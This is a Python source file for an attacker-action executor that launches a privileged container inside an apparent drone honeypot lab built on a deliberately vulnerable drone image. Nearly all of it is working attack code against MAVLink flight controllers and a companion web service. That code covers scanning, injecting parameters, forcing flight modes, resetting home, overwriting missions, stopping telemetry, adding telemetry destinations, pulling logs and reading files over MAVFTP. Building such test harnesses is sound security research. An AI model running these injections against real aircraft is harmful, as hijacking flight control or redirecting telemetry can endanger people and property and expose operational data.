"""Real-network action executor (BUILD-2).

Runs the attacker's registered actions as REAL traffic from a privileged attacker container
attached to the swarm's bootstrap-mgmt network — the SPIKE-validated path. The attack
packets actually traverse the docker network to the target companion's IP:port (proven by
pcap); `docker exec` is only how a process is launched INSIDE the attacker container, never a
localhost call inside a victim. Nothing here resolves roles or aliases — the attacker works
with the real hosts/ports it discovers by scanning.

Actions:
  drone_discovery     - scan bootstrap-mgmt for live hosts + open :3000/:5760
  fingerprint         - identify services on a discovered host (HTTP banner, MAVLink sysid)
  read_config         - GET :3000/config
  read_operational_info - GET :3000/telemetry/udp-destinations (real peer/endpoint intel)
  param_inject        - :5760 raw MAVLink PARAM_SET  (primary impact)
  flight_mode_inject  - :5760 raw MAVLink DO_SET_MODE (secondary impact)
"""
from __future__ import annotations

import json
import subprocess

MGMT_NET = "honeydrone-swarm_bootstrap-mgmt"
ATTACKER = "build2-attacker"
ATTACKER_IMAGE = "n1ckaleks/damn-vulnerable-drone-ground-control-station-lite:latest"
SUBNET_PREFIX = "10.31.250."

# --- Sustained-heartbeat helpers injected into every in-container MAVLink script.
# ROOT CAUSE (S8-R1): the companion mavlink-router attacker endpoint is a UDP server
# (Mode=Server). A UDP server learns the client's address from INbound packets and
# stops routing FC replies back once the client goes silent. The prior executor sent a
# single registration HEARTBEAT then went silent, so the router forgot it and FC
# responses (PARAM_VALUE, MISSION_*, LOG_*, FTP) were never routed back — measured
# PARAM_REQUEST_READ 0/5, PARAM_REQUEST_LIST 1/1383.
# FIX: emit a HEARTBEAT ~1 Hz for the whole read session (period 1.0s; a real
# GCS/QGC/MAVProxy heartbeats ~1 Hz continuously — comfortably under the router's
# client-expiry window). SINGLE-THREADED INTERLEAVE, not a keepalive thread: the read
# path also SENDS request messages, and a background thread touching the same pymavlink
# MAVLink object concurrently corrupts its encode/parse state (empirically still 0/5).
# So heartbeats are woven into the same recv loop that reads (recv timeout 0.4s).
_HB = (
    "def _hb(m):\n"
    "  try: m.mav.heartbeat_send(6,8,0,0,0)\n"
    "  except Exception: pass\n"
    "def _recv(m,ty,budget,match=None,hbp=1.0):\n"
    "  last=0.0; t0=time.time()\n"
    "  while time.time()-t0<budget:\n"
    "    if time.time()-last>=hbp: _hb(m); last=time.time()\n"
    "    msg=m.recv_match(type=ty,blocking=True,timeout=0.4)\n"
    "    if msg and (match is None or match(msg)): return msg\n"
    "  return None\n"
    "def _find_tgt(m,budget=12):\n"
    "  hb=_recv(m,'HEARTBEAT',budget,match=lambda x:x.get_srcSystem() not in (255,0))\n"
    "  return hb.get_srcSystem() if hb else None\n"
)


class NetworkExecutor:
    def __init__(self, attacker: str = ATTACKER):
        self.attacker = attacker
        self.attacker_ip: str | None = None

    # ---------- attacker container lifecycle ----------
    def ensure_attacker(self) -> str:
        exists = subprocess.run(["docker", "ps", "-q", "-f", f"name=^{self.attacker}$"],
                                capture_output=True, text=True).stdout.strip()
        if not exists:
            subprocess.run(["docker", "rm", "-f", self.attacker],
                           capture_output=True, text=True)
            subprocess.run(["docker", "run", "-d", "--name", self.attacker,
                            "--network", MGMT_NET, "--privileged",
                            "--entrypoint", "sleep", ATTACKER_IMAGE, "infinity"],
                           capture_output=True, text=True, timeout=60)
        r = subprocess.run(["docker", "inspect", "-f",
                            "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}",
                            self.attacker], capture_output=True, text=True)
        self.attacker_ip = r.stdout.strip()
        return self.attacker_ip

    def teardown(self) -> None:
        subprocess.run(["docker", "rm", "-f", self.attacker], capture_output=True, text=True)

    # ---------- post-hoc pcap (best-effort) ----------
    def start_capture(self) -> bool:
        has = subprocess.run(["docker", "exec", self.attacker, "sh", "-c", "command -v tcpdump"],
                             capture_output=True, text=True).stdout.strip()
        if not has:
            return False
        subprocess.run(["docker", "exec", "-d", self.attacker, "sh", "-c",
                        "tcpdump -i any -n -s0 -w /tmp/ep.pcap 'tcp port 5760 or tcp port 3000' "
                        ">/dev/null 2>&1"], capture_output=True, text=True)
        return True

    def stop_capture(self, dest: str) -> str | None:
        subprocess.run(["docker", "exec", self.attacker, "pkill", "-f", "tcpdump"],
                       capture_output=True, text=True)
        r = subprocess.run(["docker", "cp", f"{self.attacker}:/tmp/ep.pcap", dest],
                           capture_output=True, text=True)
        return dest if r.returncode == 0 else None

    # ---------- helpers ----------
    def _py(self, script: str, args: list[str], timeout: float = 40) -> str:
        r = subprocess.run(["docker", "exec", "-i", self.attacker, "python3", "-", *args],
                           input=script, capture_output=True, text=True, timeout=timeout)
        for line in reversed(r.stdout.splitlines()):
            if line.strip().startswith(("{", "[")):
                return line.strip()
        return r.stdout.strip() or ("ERR:" + r.stderr.strip()[:200])

    def _curl(self, url: str, method: str = "GET", data: str | None = None) -> tuple[str, str]:
        cmd = ["docker", "exec", self.attacker, "curl", "-s", "-m", "8",
               "-w", "\n%{http_code}"]
        if method == "POST":
            cmd += ["-X", "POST", "-H", "Content-Type: application/json"]
        if data is not None:
            cmd += ["-d", data]
        cmd.append(url)
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        out = r.stdout.rsplit("\n", 1)
        body = out[0] if len(out) == 2 else r.stdout
        code = out[1] if len(out) == 2 else "000"
        return body, code

    # ---------- actions (real network) ----------
    def drone_discovery(self) -> dict:
        # :5760 is now a UDP MAVLink server (S8-H1) — a UDP port has no TCP connect
        # handshake, so host/port detection sends a MAVLink HEARTBEAT to udp:5760 and
        # waits for a HEARTBEAT reply. :3000 (HTTP) is still TCP and probed by connect.
        script = (
            "import socket, json\n"
            "from pymavlink import mavutil\n"
            f"pre='{SUBNET_PREFIX}'\n"
            "hosts=[]\n"
            "for i in range(1,21):\n"
            "  ip=pre+str(i); ports=[]\n"
            "  s=socket.socket(); s.settimeout(0.4)\n"
            "  try:\n"
            "    s.connect((ip,3000)); ports.append(3000)\n"
            "  except Exception: pass\n"
            "  s.close()\n"
            "  if 3000 in ports:\n"
            "    try:\n"
            "      m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "      m.mav.heartbeat_send(6,8,0,0,0)\n"
            "      hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=3)\n"
            "      if hb: ports.append(5760)\n"
            "      m.close()\n"
            "    except Exception: pass\n"
            "  if ports: hosts.append({'ip':ip,'open_ports':sorted(ports)})\n"
            "print(json.dumps({'hosts':hosts}))\n")
        return json.loads(self._py(script, [], timeout=60))

    def fingerprint(self, ip: str) -> dict:
        out = {"ip": ip, "http": None, "mavlink": None}
        body, code = self._curl(f"http://{ip}:3000/config")
        if code == "200":
            out["http"] = {"port": 3000, "status": code, "service": "companion-webapp"}
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip=sys.argv[1]\n"
            "res={'port':5760,'reachable':False,'sysids':[]}\n"
            "try:\n"
            "  m=mavutil.mavlink_connection('udpout:%s:5760'%ip)\n"
            "  _hb(m)\n"
            "  t=time.time(); seen=set(); last=0.0\n"
            "  while time.time()-t<6:\n"
            "    if time.time()-last>=1: _hb(m); last=time.time()\n"
            "    hb=m.recv_match(type='HEARTBEAT',blocking=True,timeout=0.4)\n"
            "    if hb: seen.add(hb.get_srcSystem()); res['reachable']=True\n"
            "  res['sysids']=sorted(seen)\n"
            "except Exception as e: res['err']=str(e)[:80]\n"
            "print(json.dumps(res))\n")
        out["mavlink"] = json.loads(self._py(script, [ip], timeout=20))
        return out

    def read_config(self, ip: str) -> dict:
        body, code = self._curl(f"http://{ip}:3000/config")
        try:
            cfg = json.loads(body)
        except Exception:
            cfg = {}
        return {"ip": ip, "http_status": code, "config": cfg}

    def read_operational_info(self, ip: str) -> dict:
        # Real operational intel: peer/endpoint destinations the companion forwards to. Kept as
        # discovered (only the attacker's own container IP would be noise); these ARE the trail.
        body, code = self._curl(f"http://{ip}:3000/telemetry/udp-destinations")
        try:
            dests = json.loads(body)
        except Exception:
            dests = []
        return {"ip": ip, "http_status": code, "destinations": dests}

    def enumerate_parameters(self, ip: str, limit: int = 20) -> dict:
        """Real recon: pull a sample of the control interface's actual parameters (name+value)
        via MAVLink PARAM_REQUEST_LIST on :5760. The attacker learns valid parameter names from
        the target itself — no hand-feeding."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip,limit=sys.argv[1],int(sys.argv[2])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,10)\n"
            "if tgt is None: print(json.dumps({'ip':ip,'params':[],'reason':'no FC'})); sys.exit()\n"
            "m.mav.param_request_list_send(tgt,1)\n"
            "seen={}; t=time.time(); last=0.0\n"
            "while time.time()-t<8 and len(seen)<limit:\n"
            "  if time.time()-last>=1: _hb(m); last=time.time()\n"
            "  pv=m.recv_match(type='PARAM_VALUE',blocking=True,timeout=0.4)\n"
            "  if pv:\n"
            "    n=pv.param_id.strip('\\x00')\n"
            "    if n and n not in seen: seen[n]=round(float(pv.param_value),3)\n"
            "params=[{'name':k,'value':v} for k,v in list(seen.items())[:limit]]\n"
            "print(json.dumps({'ip':ip,'param_count_sampled':len(params),'params':params}))\n")
        return json.loads(self._py(script, [ip, str(limit)], timeout=35))

    def param_inject(self, ip: str, param: str, value: float) -> dict:
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip,param,value=sys.argv[1],sys.argv[2],float(sys.argv[3])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC heartbeat'})); sys.exit()\n"
            "m.mav.param_set_send(tgt,1,param.encode(),value,mavutil.mavlink.MAV_PARAM_TYPE_REAL32)\n"
            "pv=_recv(m,'PARAM_VALUE',6,match=lambda x:x.param_id.strip('\\x00')==param)\n"
            "ack=pv.param_value if pv else None\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'param':param,'requested':value,'ack_value':ack}))\n")
        return json.loads(self._py(script, [ip, param, str(value)], timeout=40))

    def flight_mode_inject(self, ip: str, custom_mode: int) -> dict:
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip,mode=sys.argv[1],int(sys.argv[2])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC heartbeat'})); sys.exit()\n"
            "m.mav.command_long_send(tgt,1,mavutil.mavlink.MAV_CMD_DO_SET_MODE,0,"
            "mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,mode,0,0,0,0,0)\n"
            "c=_recv(m,'COMMAND_ACK',6,match=lambda x:x.command==mavutil.mavlink.MAV_CMD_DO_SET_MODE)\n"
            "res=c.result if c else None\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'requested_mode':mode,'command_ack':res}))\n")
        return json.loads(self._py(script, [ip, str(custom_mode)], timeout=30))

    # ---------- one-shot control (S3) ----------
    def set_home(self, ip: str, param1: float = 1.0) -> dict:
        """MAV_CMD_DO_SET_HOME with param1=1 => use current position (no coordinates)."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip,p1=sys.argv[1],float(sys.argv[2])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC heartbeat'})); sys.exit()\n"
            "m.mav.command_long_send(tgt,1,mavutil.mavlink.MAV_CMD_DO_SET_HOME,0,p1,0,0,0,0,0,0)\n"
            "c=_recv(m,'COMMAND_ACK',6,match=lambda x:x.command==mavutil.mavlink.MAV_CMD_DO_SET_HOME)\n"
            "res=c.result if c else None\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'param1':p1,'command_ack':res}))\n")
        return json.loads(self._py(script, [ip, str(param1)], timeout=30))

    def stop_telemetry(self, ip: str) -> dict:
        body, code = self._curl(f"http://{ip}:3000/telemetry/stop-telemetry", method="POST")
        return {"ip": ip, "action": "stop_telemetry", "http_status": code, "body": body[:200]}

    def add_udp_destination(self, ip: str, dst_ip: str, port: int) -> dict:
        data = json.dumps({"ipAddress": dst_ip, "port": int(port)})
        body, code = self._curl(f"http://{ip}:3000/telemetry/add-udp-destination",
                                method="POST", data=data)
        return {"ip": ip, "action": "add_udp_destination", "dst": f"{dst_ip}:{port}",
                "http_status": code, "body": body[:200]}

    def remove_udp_destination(self, ip: str, dst_ip: str, port: int) -> dict:
        data = json.dumps({"ipAddress": dst_ip, "port": int(port)})
        body, code = self._curl(f"http://{ip}:3000/telemetry/remove-udp-destination",
                                method="POST", data=data)
        return {"ip": ip, "action": "remove_udp_destination", "dst": f"{dst_ip}:{port}",
                "http_status": code, "body": body[:200]}

    # ---------- composition tier (S3; handshakes verified in audit_out/S4) ----------
    def read_mission(self, ip: str) -> dict:
        """MISSION_REQUEST_LIST -> MISSION_COUNT.count -> per-seq MISSION_REQUEST_INT ->
        MISSION_ITEM_INT. Returns count (the clean value signal) + the transcribed seq list."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip=sys.argv[1]\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'ip':ip,'reason':'no FC'})); sys.exit()\n"
            "MT=mavutil.mavlink.MAV_MISSION_TYPE_MISSION\n"
            "m.mav.mission_request_list_send(tgt,1,MT)\n"
            "mc=_recv(m,'MISSION_COUNT',6)\n"
            "if mc is None: print(json.dumps({'ip':ip,'reason':'no MISSION_COUNT'})); sys.exit()\n"
            "cnt=mc.count\n"
            "items=[]; seqs=[]\n"
            "for s in range(cnt):\n"
            "  m.mav.mission_request_int_send(tgt,1,s,MT)\n"
            "  it=_recv(m,'MISSION_ITEM_INT',4,match=lambda x,s=s:x.seq==s)\n"
            "  if it: seqs.append(it.seq); items.append({'seq':it.seq,'command':it.command,"
            "'x':it.x,'y':it.y,'z':it.z})\n"
            "m.mav.mission_ack_send(tgt,1,0,MT)\n"
            "print(json.dumps({'ip':ip,'mission_count':cnt,'seqs':seqs,"
            "'items':items[:60]}))\n")
        return json.loads(self._py(script, [ip], timeout=60))

    def write_mission(self, ip: str, count: int, items: list) -> dict:
        """MISSION_COUNT(count) -> answer each MISSION_REQUEST_INT(seq) the vehicle asks ->
        MISSION_ACK. `items` is a list of dicts; missing fields default to a benign waypoint."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip=sys.argv[1]; cnt=int(sys.argv[2]); items=json.loads(sys.argv[3])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC'})); sys.exit()\n"
            "MT=mavutil.mavlink.MAV_MISSION_TYPE_MISSION\n"
            "F=mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT\n"
            "NAV=mavutil.mavlink.MAV_CMD_NAV_WAYPOINT\n"
            "m.mav.mission_count_send(tgt,1,cnt,MT)\n"
            "answered=[]; res=None; t=time.time(); last=0.0\n"
            "while time.time()-t<15 and len(answered)<cnt:\n"
            "  if time.time()-last>=1: _hb(m); last=time.time()\n"
            "  rq=m.recv_match(type=['MISSION_REQUEST_INT','MISSION_REQUEST','MISSION_ACK'],"
            "blocking=True,timeout=0.4)\n"
            "  if rq is None: continue\n"
            "  if rq.get_type()=='MISSION_ACK': res=rq.type; break\n"
            "  s=rq.seq; d=items[s] if s<len(items) else {}\n"
            "  m.mav.mission_item_int_send(tgt,1,s,F,NAV,0,1,0,0,0,0,"
            "int(d.get('x',0)),int(d.get('y',0)),float(d.get('z',10)),MT)\n"
            "  answered.append(s)\n"
            "if res is None:\n"
            "  a=_recv(m,'MISSION_ACK',5)\n"
            "  res=a.type if a else None\n"
            "print(json.dumps({'sent':True,'target_sysid':tgt,'count':cnt,"
            "'answered_seqs':answered,'mission_ack':res}))\n")
        return json.loads(self._py(script, [ip, str(count), json.dumps(items)], timeout=60))

    def list_logs(self, ip: str) -> dict:
        """LOG_REQUEST_LIST -> LOG_ENTRY(id,size) records."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip=sys.argv[1]\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'ip':ip,'reason':'no FC','logs':[]})); sys.exit()\n"
            "m.mav.log_request_list_send(tgt,1,0,0xffff)\n"
            "logs={}; total=None; t=time.time(); last=0.0\n"
            "while time.time()-t<8:\n"
            "  if time.time()-last>=1: _hb(m); last=time.time()\n"
            "  le=m.recv_match(type='LOG_ENTRY',blocking=True,timeout=0.4)\n"
            "  if le is None: continue\n"
            "  total=le.num_logs\n"
            "  if le.size>0 or le.id>0: logs[le.id]={'log_id':le.id,'size':le.size}\n"
            "  if total and len(logs)>=total: break\n"
            "print(json.dumps({'ip':ip,'num_logs':total,'logs':list(logs.values())}))\n")
        return json.loads(self._py(script, [ip], timeout=40))

    def download_log(self, ip: str, log_id: int, size: int, ofs: int, count: int = 90) -> dict:
        """LOG_REQUEST_DATA(id, ofs, count) -> LOG_DATA chunk (transcribed id/size/ofs)."""
        script = (
            "import sys, time, json\n"
            "from pymavlink import mavutil\n" + _HB +
            "ip=sys.argv[1]; lid=int(sys.argv[2]); ofs=int(sys.argv[3]); cnt=int(sys.argv[4])\n"
            "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
            "_hb(m)\n"
            "tgt=_find_tgt(m,12)\n"
            "if tgt is None: print(json.dumps({'sent':False,'reason':'no FC'})); sys.exit()\n"
            "m.mav.log_request_data_send(tgt,1,lid,ofs,cnt)\n"
            "ld=_recv(m,'LOG_DATA',6,match=lambda x:x.id==lid)\n"
            "if ld is None: print(json.dumps({'sent':True,'log_id':lid,'reason':'no LOG_DATA'})); sys.exit()\n"
            "head=bytes(ld.data[:ld.count])[:16].hex()\n"
            "print(json.dumps({'sent':True,'log_id':ld.id,'ofs':ld.ofs,'count':ld.count,"
            "'data_head_hex':head}))\n")
        return json.loads(self._py(script, [ip, str(log_id), str(ofs), str(count)], timeout=40))

    def mavftp_list(self, ip: str, path: str = "/logs") -> dict:
        """MAVFTP ListDirectory(path) using the S4 header fix (audit_out/S4/mavftp_fix.md):
        header `<HBBBBBBI`, size=len(path), zero-pad payload to 251. Returns entries with a
        per-entry `session_id` (index) the attacker must transcribe into mavftp_read."""
        script = _MAVFTP_LIST
        return json.loads(self._py(script, [ip, path], timeout=40))

    def mavftp_read(self, ip: str, path: str, offset: int = 0, size: int = 64) -> dict:
        """MAVFTP OpenFileRO(path) -> session+file_size -> ReadFile(session,offset,size).
        `path` is resolved by the runner from the transcribed session_id (docs/spec/03 §3)."""
        script = _MAVFTP_READ
        return json.loads(self._py(script, [ip, path, str(offset), str(size)], timeout=40))


# --- MAVFTP raw scripts (S4 fix: header '<HBBBBBBI', size=len(data), pad to 251).
# ReadFile passes rsize=<requested bytes> into the header size field (data payload empty),
# so the FC returns actual bytes; other ops keep size=len(data). ---
_MAVFTP_PREAMBLE = (
    "import sys, time, json, struct\n"
    "from pymavlink import mavutil\n" + _HB +
    "ip=sys.argv[1]\n"
    "m=mavutil.mavlink_connection('udpout:%s:5760'%ip, source_system=250)\n"
    "_hb(m)\n"
    "tgt=_find_tgt(m,12)\n"
    "if tgt is None: print(json.dumps({'reason':'no FC'})); sys.exit()\n"
    "SEQ=[0]\n"
    "def ftp(session,opcode,data=b'',offset=0,req=0,rsize=None):\n"
    "  size=rsize if rsize is not None else len(data)\n"
    "  hdr=struct.pack('<HBBBBBBI',SEQ[0],session,opcode,size,req,0,0,offset)\n"
    "  payload=(hdr+data).ljust(251,b'\\x00')[:251]\n"
    "  _hb(m)\n"
    "  m.mav.file_transfer_protocol_send(0,tgt,1,list(payload))\n"
    "  SEQ[0]+=1\n"
    "  r=_recv(m,'FILE_TRANSFER_PROTOCOL',4)\n"
    "  return bytes(r.payload) if r else None\n"
    "def parse(p):\n"
    "  if p is None: return None\n"
    "  seq,sess,op,sz,rq,bc,pad,off=struct.unpack('<HBBBBBBI',bytes(p[:12]))\n"
    "  return {'opcode':op,'size':sz,'session':sess,'offset':off,'data':bytes(p[12:12+sz])}\n"
    "OP_OPEN=4; OP_READ=5; OP_LIST=3; OP_TERM=2; OP_RESET=18\n"
)

_MAVFTP_LIST = _MAVFTP_PREAMBLE + (
    "path=sys.argv[2].encode()\n"
    "parse(ftp(0,OP_RESET))\n"
    "r=parse(ftp(0,OP_LIST,path,offset=0))\n"
    "entries=[]\n"
    "if r and r['data']:\n"
    "  for tok in r['data'].split(b'\\x00'):\n"
    "    tok=tok.strip()\n"
    "    if not tok: continue\n"
    "    kind=tok[:1]; rest=tok[1:]\n"
    "    parts=rest.split(b'\\t')\n"
    "    nm=parts[0].decode('ascii','replace')\n"
    "    sz=int(parts[1]) if len(parts)>1 and parts[1].isdigit() else None\n"
    "    entries.append({'name':nm,'size':sz,'type':kind.decode('ascii','replace')})\n"
    "files=[e for e in entries if e['type']=='F']\n"
    "for i,e in enumerate(files): e['session_id']=i\n"
    "print(json.dumps({'ip':ip,'path':sys.argv[2],'entries':entries,'files':files}))\n"
)

_MAVFTP_READ = _MAVFTP_PREAMBLE + (
    "path=sys.argv[2].encode(); offset=int(sys.argv[3]); size=int(sys.argv[4])\n"
    "parse(ftp(0,OP_RESET))\n"
    "op=parse(ftp(0,OP_OPEN,path,offset=0))\n"
    "if not op or op['opcode']!=128:\n"
    "  nak=({'opcode':op['opcode'],'err':list(op['data'][:2])} if op else None)\n"
    "  print(json.dumps({'ip':ip,'opened':False,'nak':nak})); sys.exit()\n"
    "sess=op['session']; fsize=struct.unpack('<I',op['data'][:4])[0] if len(op['data'])>=4 else None\n"
    "rd=parse(ftp(sess,OP_READ,b'',offset=offset,req=0,rsize=size))\n"
    "parse(ftp(sess,OP_TERM))\n"
    "data=rd['data'] if rd and rd.get('opcode')==128 else b''\n"
    "print(json.dumps({'ip':ip,'opened':True,'session':sess,'file_size':fsize,"
    "'offset':offset,'bytes':len(data),'data_head_hex':data[:16].hex()}))\n"
)
